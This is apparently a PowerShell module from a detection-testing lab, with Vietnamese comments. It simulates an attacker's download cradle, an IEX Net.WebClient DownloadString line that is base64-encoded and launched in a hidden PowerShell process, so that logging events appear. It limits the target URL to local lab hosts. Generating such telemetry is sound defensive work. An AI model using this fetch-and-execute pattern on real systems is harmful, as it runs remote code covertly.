<#
.NOTES
    File nay phai duoc DOT-SOURCE boi run.ps1. KHONG chay truc tiep file nay.
    URL mac dinh tro HTTP server lab (xem README).
#>

function Invoke-DownloadCradleVariant {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [string]$CradleUrl
    )

    Write-LabLog "Variant download_cradle: bat dau, URL=$CradleUrl"

    # Kiem tra URL phai la host lab, khong ra Internet.
    # 192.168.53.1 = Windows host nhin tu WSL2 qua NAT (xem lab/network.md).
    # Them IP thuc te cua ban vao danh sach nay neu mang lab khac mac dinh.
    $uri = [uri]$CradleUrl
    $allowedHosts = @('192.168.53.1','127.0.0.1','localhost')
    if ($uri.Host -notin $allowedHosts) {
        throw "REFUSING: CradleUrl host '$($uri.Host)' khong nam trong danh sach lab ($($allowedHosts -join ', '))."
    }

    $cradle = "IEX (New-Object Net.WebClient).DownloadString('$CradleUrl')"

    $enc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($cradle))
    $p = Start-Process -FilePath "powershell.exe" `
        -ArgumentList "-NoProfile","-EncodedCommand",$enc `
        -PassThru -Wait -WindowStyle Hidden

    Write-LabLog "Sub-process exit code: $($p.ExitCode)"
    Write-Host "[download_cradle] Xong. Mong doi: 4104 + Sysmon 3 toi $($uri.Host):$($uri.Port)." -ForegroundColor Green
}
